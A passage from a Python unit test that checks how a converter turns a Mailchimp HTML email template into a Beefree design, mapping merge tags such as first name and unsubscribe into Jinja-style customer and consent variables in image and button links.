        there must hold the same tags as jinja_html, and button links are plain strings."""
        src = ('<html><body><table width="600"><tr><td><a href="https://shop.example/?u=*|FNAME|*">'
               '<img src="https://img.example/a.png" alt="For *|FNAME|*" width="300"></a></td></tr>'
               '<tr><td align="center"><a href="*|UNSUB|*" style="background-color:#222;color:#fff;padding:12px 24px;display:inline-block">Unsubscribe</a></td></tr>'
               '<tr><td><p>Example Co, 1 Main St</p></td></tr></table></body></html>')
        _, result, _, payload, _, _ = self.convert(self.fixture("links.html", src), esp="mailchimp")
        self.assertTrue(result["ok"], result["errors"])
        bee = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])
        mods = [m for r in bee["page"]["rows"] for c in r["columns"] for m in c["modules"]]
        image = next(m["descriptor"]["image"] for m in mods if m["type"].endswith("-image"))
        self.assertIn("{{ customer.first_name", image["href"])
        self.assertIn("{{ customer.first_name", image["alt"])
        button = next(m["descriptor"] for m in mods if m["type"].endswith("-button"))
        self.assertEqual(button["href"], "{{ consent.page }}")
        self.assertEqual(button["button"]["href"], "{{ consent.page }}")

if __name__ == "__main__":
    unittest.main()
